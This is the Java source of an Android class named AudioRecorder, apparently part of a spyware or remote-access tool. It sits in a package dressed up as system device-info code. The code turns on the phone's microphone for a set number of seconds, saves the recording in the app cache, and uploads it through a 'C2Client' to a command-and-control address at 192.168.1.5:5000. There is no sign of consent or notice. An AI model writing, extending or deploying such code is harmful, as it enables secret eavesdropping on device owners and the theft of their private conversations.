package com.system.deviceinfo;

import android.content.Context;
import android.media.MediaRecorder;
import org.json.JSONObject;
import java.io.File;
import java.io.FileInputStream;

public class AudioRecorder {
    
    public static JSONObject record(Context ctx, int durationSeconds) {
        JSONObject result = new JSONObject();
        MediaRecorder recorder = null;
        try {
            String outputFile = ctx.getCacheDir().getAbsolutePath() + "/recording_" + System.currentTimeMillis() + ".3gp";
            
            recorder = new MediaRecorder();
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            recorder.setOutputFile(outputFile);
            
            recorder.prepare();
            recorder.start();
            
            Thread.sleep(durationSeconds * 1000L);
            
            recorder.stop();
            recorder.release();
            
            // 上传录音
            File audioFile = new File(outputFile);
            FileInputStream fis = new FileInputStream(audioFile);
            byte[] data = new byte[(int) audioFile.length()];
            fis.read(data);
            fis.close();
            
            C2Client.uploadFile("http://192.168.1.5:5000", 
                "audio_" + System.currentTimeMillis() + ".3gp", data);
            
            result.put("status", "recorded");
            result.put("duration", durationSeconds);
            result.put("size", data.length);
            
        } catch (Exception e) {
            try { result.put("error", e.getMessage()); } catch (Exception ex) {}
            if (recorder != null) {
                try { recorder.release(); } catch (Exception ex) {}
            }
        }
        return result;
    }
}
